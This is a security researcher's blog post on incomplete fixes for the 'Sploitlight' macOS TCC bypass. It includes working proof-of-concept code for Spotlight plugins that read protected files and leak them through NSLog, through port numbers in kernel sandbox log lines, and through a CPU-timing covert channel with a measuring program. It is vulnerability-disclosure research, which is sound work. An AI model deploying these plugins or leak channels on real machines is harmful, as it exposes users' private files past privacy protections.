# Variant analysis for Sploitlight
For this blogpost I'd like to discuss assessing fixes of vulnerabilities, and how those fixes might be incomplete.  
We will be discussing several topics today - macOS TCC, side-channel attacks and logic bugs.

## Background - Sploitlight
The macOS `TCC` is a mechanism that protects access to private files. I have discussed that in length [before](https://github.com/yo-yo-yo-jbo/macos_tcc/) and have found many TCC bypasses in the past.  
One of my findings in 2025 was nicknamed "Sploitlight", and it's extremely simple - the macOS Spotlight (which is a file indexing service) allows plugins to be loaded just by dropping them in a specific folder.  
Those plugins are heavily [sandboxed](https://github.com/yo-yo-yo-jbo/macos_sandbox/) - they cannot write to any files, they cannot do network connections and so on. However, they are also privileged - they export a function (`GetMetadataForFile`) that gets a file path and can arbitrarily read it - bypassing all TCC restrictions!  
That is possible due to the running process (`mdworker`) having special Entitlements that in essence whitelist it - I've discussed those things in the past.  
My point was always the same - if you can read arbitrary file contents, it's game over - you will always find a way to leak those bytes out, even if the process is heavily restricted.  
In my first "Sploitlight" variant, I have simply decided to leak data using the standard [NSLog](https://developer.apple.com/documentation/foundation/nslog):

```objective-c
Boolean GetMetadataForFile(void *thisInterface, CFMutableDictionaryRef attributes, CFStringRef contentTypeUTI, CFStringRef pathToFile)
{
    // Get file size
    NSString *filePath = (__bridge NSString *)pathToFile;
    NSFileHandle* handle = [NSFileHandle fileHandleForReadingAtPath:filePath];
    NSUInteger fileSize = [handle seekToEndOfFile];
    [handle seekToFileOffset:0];
    NSLog(@"POC: file %@ has size: %lu", pathToFile, (unsigned long)fileSize);

    // Read file in chunks
    const NSInteger CHUNK_SIZE = 40;
    NSInteger offset = 0;
    while (YES) {
        @autoreleasepool {
            NSData* data = [handle readDataOfLength:CHUNK_SIZE];
            if ([data length] == 0) {
                break;
            }
            const char* bytes = (const char*)[data bytes];
            NSUInteger capacity = [data length] * 2;
            NSMutableString *sbuf = [NSMutableString stringWithCapacity:capacity];
            for (NSInteger i = 0; i < [data length]; i++)
            {
                [sbuf appendFormat:@"%02X", (unsigned int)(NSUInteger)bytes[i]];
            }
            NSLog(@"POC: file %@ leak at offset %lu: %@", pathToFile, offset, sbuf);
            offset += [data length];
        }
    }

    // Free handle and return
    [handle closeFile];
    return true;
}
```

The findings were presented [in a blogpost](https://www.microsoft.com/en-us/security/blog/2025/07/28/sploitlight-analyzing-a-spotlight-based-macos-tcc-vulnerability/) as well as in the [ObjectiveByTheSea conference](https://www.youtube.com/watch?v=xLKaxQJcmc4). In that time I also hinted the fix wasn't good enough.

## The fix and the bypass
Apple has assigned the bug [CBE-2025-31199](https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2025-31199) and fixed it.  
Apparently, their fix was simple - prohibiting using the `NSLog` by Spotlight plugins.  
As I noted in the conference talk (and in my correspondence with Apple) - this is not enough, and there are plenty of other ways to leak data out.  
One funny way (which I reported as "Sploitlight2" and got assigned [CVE-2025-43409](https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2025-43409)) is *still leaking data using the logs*.  
However, instead of my plugin doing it - I let the kernel itself do it, abusing the sandboxing rules themselves!  

```objective-c
void openSocket(uint8_t byte) {
    int sockfd = socket(AF_INET, SOCK_STREAM, 0);
    if (sockfd < 0) {
        NSLog(@"Failed to create socket");
        return;
    }

    struct sockaddr_in serv_addr;
    memset(&serv_addr, 0, sizeof(serv_addr));
    serv_addr.sin_family = AF_INET;
    serv_addr.sin_port = htons(1000+byte);
    if (inet_pton(AF_INET, "8.8.8.8", &serv_addr.sin_addr) <= 0) {
        NSLog(@"Invalid address");
        close(sockfd);
        return;
    }

    connect(sockfd, (struct sockaddr *)&serv_addr, sizeof(serv_addr));
    close(sockfd);
}

Boolean GetMetadataForFile(void *thisInterface, CFMutableDictionaryRef attributes, CFStringRef contentTypeUTI, CFStringRef pathToFile)
{
    // Open file
    NSString *filePath = (__bridge NSString *)pathToFile;
    NSFileHandle* handle = [NSFileHandle fileHandleForReadingAtPath:filePath];

    while (true)
    {
        NSData *byteData = [handle readDataOfLength:1];
        if ([byteData length] == 0) {
            break; // EOF
        }

        uint8_t byte;
        [byteData getBytes:&byte length:1];
        openSocket(byte);
    }

    // Free handle and return
    [handle closeFile];
    return true;
}
```

Here what we do is read the file byte-by-byte and leaking each byte by trying to open a socket (and failing purposely).  
Let's say we want to leak the byte `0xAB`. We call `openSocket` and trying to open a socket to `8.8.8.8:1171` (because we add `1000` to the port number).  
This fails due to the sandboxing rules I've mentioned - but interestingly, the kernel writes the output in a way that leaks the port!  
In our example, byte `0xAB` turned into port `1171`, and then the kernel writes:

```
Sandbox: mdworker(46401) deny(1) network-outbound remote:*1171
```

This lets us fetch the byte from the log of course.

## Sploitlight3 - the quest for more leaks
A day after Sploitlight2 was patched, I've decided to test and see what Apple have done - indeed, the logs from `mdworker` simply disappeared!  
So, I had to come up with a new strategy.  
One interesting thing you can do is leaking bytes out using CPU spikes. Here's some C code that demonstrates this:

```c
void leakSingleBit(uint8_t bit)
{
    // Grind CPU on high and sleep on low
    struct timespec ts;
    int base;

    if (bit)
    {
        clock_gettime(CLOCK_MONOTONIC, &ts);
        base = ts.tv_sec;
        while (ts.tv_sec - base < 1)
        {
            clock_gettime(CLOCK_MONOTONIC, &ts);
        }
    }
    else
    {
        sleep(1);
    }
}

void leakSingleByte(uint8_t byte)
{
    // Leak bit-by-bit
    for (int i = 0; i < 8; i++)
    {
        leakSingleBit(byte & 1);
        byte >>= 1;
    }
}
```

As you can see - every second I leak a bit by either grinding CPU (representing the value `1`) or sleeping (representing the value `0`).  
On macOS, measuring CPU time of an arbitrary process is quite straightforward:

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <libproc.h>
#include <inttypes.h>
#include <time.h>

void measure(pid_t pid)
{
    struct proc_taskinfo info = { 0 };
    int status = 0;
    uint64_t cpu_time = 0;
    uint64_t last = 0;

    // Measure forever (or while the target process is alive)
    for (;;)
    {
        // Get info
        status = proc_pidinfo(pid, PROC_PIDTASKINFO, 0, &info, sizeof(info));
        if (sizeof(info) != status)
        {
            goto cleanup;
        }
       
        // Calculate CPU time
        cpu_time = info.pti_total_user + info.pti_total_system;

        // Print out and update diff
        printf("%" PRIu64 "\n", cpu_time - last);
        last = cpu_time;
    }

cleanup:

    // Finish
    return;
}
```

When running the leaking program to leak the byte `0xAB`, you'll get a graph for the measurement:
![Leaking bits over CPU](cpu_leak.png)

Each second I heuristically check if there's a "CPU grind" (can come up with different metrics here) - we leak `11010101`.  
Since we leak from the LSB - we need to reverse it and convert to a byte: `10101011` = `0xAB`.  
Of course, we have two problems:
1. This is quite slow. We can probably compress more data, work on better resolutions than 1 second etc. but it requires more work.
2. Clock synchronization between the measuring part and the leaker. This can be done via "start of leak" signal, similarly to what signaling protocols do.

Since I am lazy, I tried thinking of the ultimate way of leaking data out - and then I realized I do not need to resort to any of those things!

